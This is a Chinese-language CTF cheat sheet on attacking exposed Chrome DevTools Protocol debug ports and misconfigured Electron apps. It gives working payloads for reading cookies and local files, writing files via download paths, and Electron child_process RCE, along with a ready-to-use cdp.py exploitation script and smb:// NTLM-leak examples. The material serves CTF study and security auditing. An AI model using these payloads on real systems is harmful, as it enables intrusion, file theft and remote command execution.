---
title: Chrome DevTools 协议与 Electron：调试端口未授权到渲染进程 RCE
categories: ["web"]
topics: ["Chrome DevTools Protocol", "remote-debugging-port", "Electron", "contextBridge", "asar", "IPC 校验"]
signals: ["9222/json/list", "webSocketDebuggerUrl", "nodeIntegration: true", "contextIsolation: false", "app.asar", "ipcRenderer.invoke"]
load_when: 题目给了一个 9222/9229 端口、Docker 里有 Chrome/Puppeteer、或给了 exe/dmg/asar 需要从 Web 侧打通渲染进程到文件或命令执行时加载
---

# Chrome DevTools 协议与 Electron：调试端口未授权到渲染进程 RCE

> **适用版本**：Chromium/Chrome 63+（多客户端 CDP）、Electron 5/12/20（三个安全默认值分界）、Node 18+
> **最后更新**：2026-12-06
> **覆盖**：CDP HTTP/WS 端点与鉴权边界、`Runtime.evaluate`/`Target.createTarget`/`Page.navigate`/`Page.setDownloadBehavior`、无沙箱容器、Electron `webPreferences`、preload/IPC 白名单、`will-navigate`、`shell.openExternal`、asar 判读顺序
> **不覆盖**：Electron 逆向深水区（fuses、重打包、webcrack、bytecode）见 `reverse-electron-js.md`；`file://` 路径穿越语义见 `web-client-side-path-traversal.md`；渲染进程 XSS 见 `web-client-side-xss.md`

## 识别与 Triage

三信号之一即读本文：①`nmap`/`curl` 通 `9222`、`9229`、`8315` 且 `GET /json/list` 返回 JSON 数组；②响应头或首页含 `Electron`、`app.asar`、`chrome-remote-interface`、`X-Application-Name`；③题目附件是 `.exe`/`.dmg`/`.AppImage`，`resources/` 下有 `app.asar`。

```bash
for p in 9222 9229 9333 8443 8315; do
  curl -s -m 2 "http://$T:$p/json/version" && echo " <== $p OPEN"; done
curl -s "http://$T:9222/json/list" | head -60        # id/type/title/url/webSocketDebuggerUrl
curl -s "http://$T:9222/json/protocol" | head -c 200 # 能拿到 schema = 完全可控
```

| 现象 | 推断 | 下一步 |
|---|---|---|
| `/json/list` 返回空数组 `[]` | 端口开着但无可调试 target | 用 `PUT /json/new?url=...` 造一个 |
| `GET /json/new` 回 405 + "supports only PUT verb" | 是新版 Chrome | 改 `-X PUT` |
| `/json/version` 有 `webSocketDebuggerUrl` | browser target 可取 | 直接连 browser 级 WS，做 `Target.createTarget` |
| 连 WS 回 403 | `--remote-allow-origins` 未含你的 Origin | 去掉 `Origin` 头（脚本默认不带） |
| 页面里有 `nodeIntegration` 类报错 | Electron 渲染进程 | 先试 `typeof require` |
| `resources/app.asar` 存在 | 打包产物 | `npx asar extract` 后读 `main`/`preload` |

## 核心知识点

### 1. CDP 的 HTTP 面

Chrome 起 `--remote-debugging-port=9222` 后同时开 HTTP 与 WS。官方原文："CDP exposes a wide range of high-privilege capabilities, so protocol clients are assumed to be trusted. CDP is not a public or supported API for Chrome"——**没有鉴权**，能连就能读 Cookie、读文件、执行 JS。

| 端点 | 方法 | 作用 |
|---|---|---|
| `/json/version` | GET | `Browser`/`Protocol-Version`/`User-Agent`/`webSocketDebuggerUrl` |
| `/json` = `/json/list` | GET | target 列表（按最后活动倒序；`?for_tab` 才含 `tab` 类型） |
| `/json/new?{url}` | **PUT** | 新建 target，GET/POST 回 405 |
| `/json/activate/{id}` | GET | 激活；404 "No such target id: {id}" |
| `/json/close/{id}` | GET | 关闭 |
| `/json/protocol` | GET | 本 build 的完整 JSON schema |
| `/devtools/browser/{guid}` | WS | browser target（可 `Target.*`） |
| `/devtools/page/{targetId}` | WS | 单页（可 `Runtime.*`/`Page.*`） |

target descriptor 字段：`id`（UUIDv4）、`parentId`、`type`、`title`、`description`、`url`、`faviconUrl`、`webSocketDebuggerUrl`、`devtoolsFrontendUrl`。`type` 取值含 `page`/`tab`/`iframe`（OOPIF）/`worker`/`shared_worker`/`service_worker`/`worklet`/`browser`/`webview`/`background_page`/`app`/`other`——打 `service_worker` 常被忽略，能读到 SW 的作用域与缓存。

### 2. CDP 的安全限制（为什么网页打不动、脚本却可以）

| 限制 | 行为 | 原文/细节 |
|---|---|---|
| Host 头校验 | 只接受 IP 字面量或 `localhost`，否则 500 | "Host header is specified and is not an IP address or localhost." |
| WS Origin 校验 | 带 `Origin` 必须匹配 `--remote-allow-origins`（或 `*`），否则 403 | **不带 Origin（Python/Node/Puppeteer）默认放行** |
| 无 CORS | 从不发 `Access-Control-Allow-Origin` | 浏览器 SOP 挡住网页读 target 列表 |
| 防嵌套 | `/json/*` 发 `frame-ancestors 'none'`，`/` 发 `X-Frame-Options: DENY` | 不能 iframe 拖框 |

**关键推论**：Host 校验只要求「是 IP」。从远端 `curl http://10.0.0.5:9222/json/list` 发的是 `Host: 10.0.0.5:9222`，**照样通过**。所以真正决定暴露与否的是 `--remote-debugging-address`（默认 `127.0.0.1`，Docker 里常见改 `0.0.0.0`），不是校验逻辑。浏览器内 JS 则被「无 CORS + Origin 校验」双重挡住，故 Web 侧打 CDP 需 SSRF 或 `--remote-allow-origins=*`（CTF 常见）。

### 3. 三个高价值命令

```js
// 在 page target 上：读页面能读的一切（含 document.cookie、localStorage）
{"id":1,"method":"Runtime.evaluate","params":{"expression":"document.cookie","returnByValue":true}}

// 在 browser target 上：开一个 file:// target，再读它
{"id":2,"method":"Target.createTarget","params":{"url":"file:///C:/Windows/win.ini"}}
{"id":3,"method":"Page.navigate","params":{"url":"file:///etc/passwd"}}  // 需 page target
// 然后对该 target Runtime.evaluate: document.body.innerText

// 改下载落点 = 任意路径写文件
{"id":4,"method":"Page.setDownloadBehavior","params":{"behavior":"allow","downloadPath":"C:\\Users\\Public"}}
```

`Runtime.evaluate` 参数：`expression`、`objectGroup`、`includeCommandLineAPI`、`silent`、`returnByValue`、`generatePreview`、`throwOnSideEffect`、`timeout`、`scopeNumber`；返回 `result`(RemoteObject) 与 `exceptionDetails`。参数按 Stable 1.3 记，各 build 差异**需实测**（`/json/protocol` 自查最准）。`file://` 从 CDP 打开在部分版本被拦——被拦时退 `Page.setDownloadBehavior` + 让页面触发下载。

### 4. Puppeteer/Playwright 以 `--no-sandbox` 跑在容器里

CTF bot 镜像几乎都这么写：`--no-sandbox --disable-dev-shm-usage --remote-debugging-address=0.0.0.0`。后果：①渲染进程沙箱没了，一次渲染漏洞直达 root（容器里常是 root）；②调试端口对外，等于把「以 root 执行 JS」的能力挂到网络；③`/tmp` 可写且常被 app 读 → CDP 写文件后等应用加载。判定：`/json/version` 的 `User-Agent` 含 `HeadlessChrome`；`http://$T:9222/json/list` 里 `type: "page"` 的 `url` 是 `about:blank` 或 `http://localhost:3000`。

### 5. Electron 的四个安全默认值

| 项 | 默认 | 翻转后果 |
|---|---|---|
| `nodeIntegration` | **5.0.0 起 `false`** | `true` → 渲染进程直接 `require('fs')`/`child_process` |
| `contextIsolation` | **12.0.0 起 `true`** | `false` → 页面 JS 与 preload 同 world，可篡改 `contextBridge` 暴露物 |
| `sandbox` | **20.0.0 起 `true`** | `false` → preload 有完整 Node |
| `webSecurity` | `true` | `false` → 同源策略失效（老手写 `file://` 页面常关） |

官方警告：关掉 `contextIsolation` **同时关掉 process sandboxing**，不管 `sandbox: false` 还是全局都拦不住。于是 `nodeIntegration: true` + `contextIsolation: false` 的页面拿到 XSS 就是 RCE：

```js
require('child_process').exec('calc.exe');                    // Windows
require('child_process').execSync('id').toString();           // Linux
require('fs').readdirSync('/').join('\n');
```

一行判定：`typeof require` / `typeof process` / `process.versions.electron`。若 `contextIsolation: true` 但页面能 `typeof require === 'function'`，说明 `sandbox: false` 且 preload 往 world 里塞了东西——查 `Object.keys(window)` 找暴露名。

### 6. `@electron/remote`、`shell.openExternal`、`loadURL`

- `@electron/remote`（旧 `remote` 模块）：渲染进程 `require('@electron/remote')` 直接拿到主进程 API，`remote.require('child_process').exec(...)` 即 RCE。出现 `enableRemoteModule: true` 或 preload 里 `require('@electron/remote/main').initialize()` 就是这条路。
- `shell.openExternal(url)`：官方文档把 `shell.openExternal(USER_CONTROLLED_DATA_HERE)` 直接标 Bad。`file:///C:/Windows/System32/calc.exe` 可起进程；`smb://attacker/share` 触发 **NTLM 外带**（Windows 上等价一次强制认证，见 `web-kerberos-ntlm-web.md`）；`http://` 可钓 OAuth code。
- `win.loadURL(userInput)`：缺 `will-navigate` 校验时把用户输入当 URL 加载，`file://`、`javascript:`、`https://evil` 都能进。官方点名 `startsWith('https://example.com')` 会放过 `https://example.com.attacker.com`——必须用 `new URL(u).origin === 'https://example.com'`。

### 7. preload 与 IPC 白名单绕过

脆弱写法：`contextBridge.exposeInMainWorld('api', { invoke: (ch, ...a) => ipcRenderer.invoke(ch, ...a) })`——通道名不受限，等于把整个 `ipcRenderer` 交出去。主进程侧若任何 handler 做了 `exec`/`readFile`/`openPath`，即可横向。

另一类漏洞是**不校验发送者**：主进程 `ipcMain.handle('x')` 里不查 `event.senderFrame`。官方要求用 `frame.origin`（不是 URL）判定，因为 `about:blank`/`blob:`/sandboxed 文档的 URL 不标识控制者。CTF 路径：在攻击者 iframe 里 `parent.api.invoke('x', payload)`。

还有 `ipcRenderer.on` 直接被 `exposeInMainWorld` 暴露——回调第一参是 `IpcRendererEvent`，带 `sender`，等于拿到整个 `ipcRenderer`。

### 8. asar 判读顺序（细节见 `reverse-electron-js.md`）

1. `npx asar list app.asar | head -50` 看是否明文；`npx asar extract app.asar out` 后读 `package.json` 的 `main`。
2. `main.js` 里每个 `new BrowserWindow({webPreferences:{...}})` 的四个开关。
3. `preload.js`：`exposeInMainWorld` 暴露名、`ipcRenderer.invoke/on` 通道、有无 `@electron/remote`。
4. 主进程 `ipcMain.handle/on`：找 `exec`/`spawn`/`readFile`/`openExternal`/`loadURL`。
5. `app.asar.unpacked/` 与 `resources/` 下原生模块；`strings app.exe | findstr /i "asar:integrity remote-debugging"` 粗筛。

## 攻击链与解题流程

### Step 1：确认调试端口与 target

**目的**：区分「端口开着」与「能执行 JS」。

```bash
curl -s "http://$T:9222/json/version"; echo
curl -s "http://$T:9222/json/list" | python3 -c "import sys,json;[print(t['type'],t['url'],t['webSocketDebuggerUrl']) for t in json.load(sys.stdin)]"
```

**失败分支**：连接被拒 → 端口只绑 `127.0.0.1`，需 SSRF 或容器内跳板；回 500 且报文含 "Host header" → 用 IP 直连别用域名；列表为空 → `curl -X PUT "http://$T:9222/json/new?about:blank"`。

### Step 2：连 WS 读页面上下文

**目的**：拿 Cookie/localStorage/token，确认可控面。

```bash
python3 cdp.py --host $T --port 9222 --eval "location.href+' | '+document.cookie"
```

**失败分支**：WS 403 → 脚本意外带了 `Origin`，删掉即可；`Runtime.evaluate` 回 `exceptionDetails` → 该 target 是 `service_worker`/`iframe`，`document` 不存在，改 `self.location`；连上立刻 `Inspector.detached` → target 被关，重列再连。

### Step 3：落到文件系统

**目的**：把「读页面」升级为「读主机」。

```bash
python3 cdp.py --host $T --port 9222 --new-target "file:///etc/passwd" --eval "document.body.innerText"
python3 cdp.py --host $T --port 9222 --eval "fetch('file:///flag').then(r=>r.text()).then(t=>t)" --await
```

**失败分支**：新 target 秒关 → 版本禁止 `file://`，改 `Page.setDownloadBehavior` + 让页面导出 Blob 下载；`innerText` 为空 → 是 PDF/二进制，改 `Page.captureSnapshot` 或 `fetch().then(r=>r.arrayBuffer())`。

### Step 4：Electron 侧从 XSS 到 RCE

**目的**：确认 webPreferences 组合，决定用哪条出口。

```js
// 一次性探针（粘进 Console 或 CDP Runtime.evaluate）
({require: typeof require, electron: (typeof process!=='undefined' && process.versions && process.versions.electron) || null,
  exposed: Object.getOwnPropertyNames(window).filter(k=>/api|bridge|electron|ipc/i.test(k))})
```

**失败分支**：`require` 是 undefined 且 `exposed` 空 → 走 preload 暴露名，找 `invoke` 型 API 逐个试通道名；`contextIsolation:true` 但 `sandbox:false` → preload 有完整 Node，找 preload 里把 `require` 或 `process` 挂到 window 的写法；全都没有 → 回 CDP 路线。

### Step 5：打包产物静态定案

**目的**：拿不到运行时就把配置读出来，说明 RCE 可达性。

```bash
npx asar extract resources/app.asar out && grep -rn "webPreferences\|contextBridge\|ipcMain\|openExternal\|loadURL" out --include=*.js | head -40
```

**失败分支**：`asar` 报 "Unable to extract" → 有 ASAR integrity 或不是 asar（试 `7z l`），或看 `app.asar.unpacked`；全为 bytecode（`.jsc`）→ 逆向工作量转移，见 `reverse-electron-js.md`。

## 常见变体与绕过

| 变体 | 触发条件 | 要点 |
|---|---|---|
| 端口对外但只绑回环 | 容器里 `--remote-debugging-address` 未改 | 从 SSRF/同容器服务打 `127.0.0.1:9222` |
| `--remote-allow-origins=*` | 为兼容前端调试放开 | 网页可直连 WS，XSS 即可控浏览器 |
| `/json/new` 造 target | 原 target 全关 | 只能 PUT；新 target 的 `url` 可控即 `file://` |
| `service_worker` target | PWA/Workbox 应用 | 改 `self.registration`/缓存，持久化后门 |
| `--no-sandbox` 容器 | CTF bot 标配 | 渲染漏洞直达 root；`/tmp` 可写常被 app 读 |
| `nodeIntegration: true` + `contextIsolation: false` | 老 Electron 应用 | 页面 XSS 即 `require('child_process')` |
| preload 暴露泛化 `invoke` | `invoke:(ch,...a)=>ipcRenderer.invoke(ch,...a)` | 通道名任意 → 枚举主进程 handler |
| `ipcMain.handle` 不查 sender | 多窗口/iframe 应用 | 攻击者 iframe 里调 `parent.api.invoke` |
| `shell.openExternal` 收用户输入 | 链接点击/协议注册 | `file://` 起进程、`smb://` 外带 NTLM |
| `will-navigate` 用 `startsWith` | 自研 URL 白名单 | `https://example.com.attacker.com` 绕过 |
| `webSecurity: false` | 手写 `file://` 页面 | 同源策略失效，任意读本地 HTML |
| asar 明文 | 未开 ASAR integrity | `npx asar extract` 直接读源码 |

## 工具与脚本模板

| 工具 | 版本 | 用途 | 备注 |
|---|---|---|---|
| `curl` | 7.80+ | 探 `/json/*`、`-X PUT` 建 target | Windows 自带偏旧 |
| `python3` | 3.9+ | 跑 CDP 脚本 | 需 `websocket-client`（`pip install websocket-client`） |
| `websocket-client` | 1.x | CDP 的 WS 客户端 | 不传 `Origin` 才能过校验 |
| `npx asar` | `@electron/asar` 3.x | 解包/列目录 | `asar list`/`asar extract` |
| `strings` | binutils / Sysinternals | 二进制粗筛 | Windows 用 `strings64.exe` |

**脚本 1：`cdp.py`（列 target / 执行 JS / 新建 target / 读文件）**

```python
#!/usr/bin/env python3
# pip install websocket-client
# usage: python3 cdp.py --host 10.0.0.5 --eval "document.cookie"
import argparse, json, urllib.request, websocket

def http(host, port, path, method="GET"):
    req = urllib.request.Request(f"http://{host}:{port}{path}", method=method)
    with urllib.request.urlopen(req, timeout=5) as r:
        return r.read().decode("utf-8", "replace")

def targets(host, port):
    return json.loads(http(host, port, "/json/list"))

def call(ws, mid, method, params=None):
    ws.send(json.dumps({"id": mid, "method": method, "params": params or {}}))
    while True:                       # 跳过事件，只认自己的 id
        msg = json.loads(ws.recv())
        if msg.get("id") == mid:
            return msg

ap = argparse.ArgumentParser()
ap.add_argument("--host", default="127.0.0.1"); ap.add_argument("--port", type=int, default=9222)
ap.add_argument("--eval"); ap.add_argument("--await", action="store_true")
ap.add_argument("--new-target"); ap.add_argument("--list", action="store_true")
a = ap.parse_args()

if a.list:
    for t in targets(a.host, a.port):
        print(f"{t['type']:<14}{t['url'][:70]:<72}{t['webSocketDebuggerUrl']}")
    raise SystemExit

if a.new_target:
    print(http(a.host, a.port, "/json/new?" + urllib.parse.quote(a.new_target, safe=":/"), "PUT"))

ts = [t for t in targets(a.host, a.port) if t["type"] == "page"] or targets(a.host, a.port)
ws = websocket.create_connection(ts[0]["webSocketDebuggerUrl"], timeout=10)  # 不带 Origin
expr = f"(async()=>{{const v=await ({a.eval});return typeof v==='string'?v:JSON.stringify(v)}})()" if a.await else a.eval
r = call(ws, 1, "Runtime.evaluate", {"expression": expr, "returnByValue": True, "awaitPromise": a.await})
print(json.dumps(r.get("result", r), ensure_ascii=False, indent=2))
```

**脚本 2：Electron 产物一次性静态审计**

```bash
set -e
APP="${1:?usage: audit.sh app.asar}"
npx --yes @electron/asar list "$APP" | head -40
npx --yes @electron/asar extract "$APP" out
echo '--- webPreferences ---'; grep -rn --include=*.js -E "webPreferences|nodeIntegration|contextIsolation|sandbox:|webSecurity|enableRemoteModule" out | head -30
echo '--- preload 暴露面 ---'; grep -rn --include=*.js -E "exposeInMainWorld|contextBridge|ipcRenderer\.(invoke|send|on)" out | head -30
echo '--- 主进程高危 ---'; grep -rn --include=*.js -E "ipcMain\.(handle|on)|child_process|shell\.openExternal|\.loadURL\(" out | head -30
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
|---|---|---|
| 以为 Host 头校验能防远程 | 远端 `curl` 一样通 | 校验只要求「是 IP 字面量」，用 `curl http://IP:9222/json/list` 自证 |
| 以为网页能直连 CDP | 浏览器里 `fetch` 报 CORS | 服务端不发 `ACAO`；需 SSRF 或 `--remote-allow-origins=*` |
| WS 403 就当端口不可用 | 手写客户端连着 Origin 头 | 去掉 `Origin`；或让 Origin 匹配 `--remote-allow-origins` |
| `GET /json/new` 报 405 | "supports only PUT verb" | 改成 `curl -X PUT` |
| 只测 `/json/list` | 空数组就放弃 | `/json/version` 有 `webSocketDebuggerUrl` 即可连 browser target 造新页 |
| 把 empty list 当无权限 | `[]` | 端口仍可控；`PUT /json/new?about:blank` 后再列 |
| 以为 `file://` 一定能开 | 新 target 秒关 | 版本差异，需 `--allow-file-access-from-files`；改下载落点路线 |
| 把 `typeof require` 当唯一判据 | 无 `require` 就判不可 RCE | `contextIsolation:true` 时看 preload 暴露名与 `invoke` 通道 |
| 只 grep `nodeIntegration` | 漏 `sandbox:false` / `@electron/remote` | 一并 grep `contextIsolation`/`sandbox`/`enableRemoteModule` |
| 用 `startsWith` 判 origin | 白名单被 `example.com.attacker.com` 绕过 | 用 `new URL(u).origin ===` 复测 |
| 忽略 `service_worker` target | 只看 `page` | `/json/list` 里 `type` 过滤；SW 能持久化 |
| 忽略下载目录 | 写文件后找不到 | `Page.setDownloadBehavior` 的 `downloadPath` 与 app 读取路径要对齐 |

## 进阶方向

- **CDP 生命周期武器化**：`Target.setDiscoverTargets` + `Target.attachedToTarget` 常驻监听，新页面一开就注入。
- **DNS 重绑定打回环端口**：绕「端口只绑 `127.0.0.1`」，与 `web-browser-security-boundaries.md` 的地址空间判定同源。
- **Electron IPC 面枚举**：从 asar 静态表反推 `ipcMain` 通道 → 运行时爆破 `invoke(ch)`，找未校验 sender 的 handler。
- **自定义协议 handler**：`protocol.handle('app://')` 里若拼路径，可与 `web-client-side-path-traversal.md` 的 WHATWG 规范化联动。

## 参考来源

1. Chrome DevTools Protocol — 官方协议站（端点、target 类型、安全限制） — https://chromedevtools.github.io/devtools-protocol/（访问于 2026-12-06）
2. ChromeDevTools/devtools-protocol — README（三套 schema、`--remote-debugging-port` 的 `/json/protocol`） — https://github.com/ChromeDevTools/devtools-protocol（访问于 2026-12-06）
3. ChromeDevTools/devtools-protocol — `json/js_protocol.json`（`Runtime.evaluate` 参数） — https://github.com/ChromeDevTools/devtools-protocol/blob/master/json/js_protocol.json（访问于 2026-12-06）
4. Electron — Security（20 条清单、默认值、`will-navigate`/`openExternal`/IPC 校验） — https://www.electronjs.org/docs/latest/tutorial/security（访问于 2026-12-06）
5. Electron — Context Isolation — https://www.electronjs.org/docs/latest/tutorial/context-isolation（访问于 2026-12-06）
6. Electron — Process Sandboxing — https://www.electronjs.org/docs/latest/tutorial/sandbox（访问于 2026-12-06）
7. Electron — Fuses — https://www.electronjs.org/docs/latest/tutorial/fuses（访问于 2026-12-06）
8. electron/asar — ASAR 归档格式与 CLI — https://github.com/electron/asar（访问于 2026-12-06）
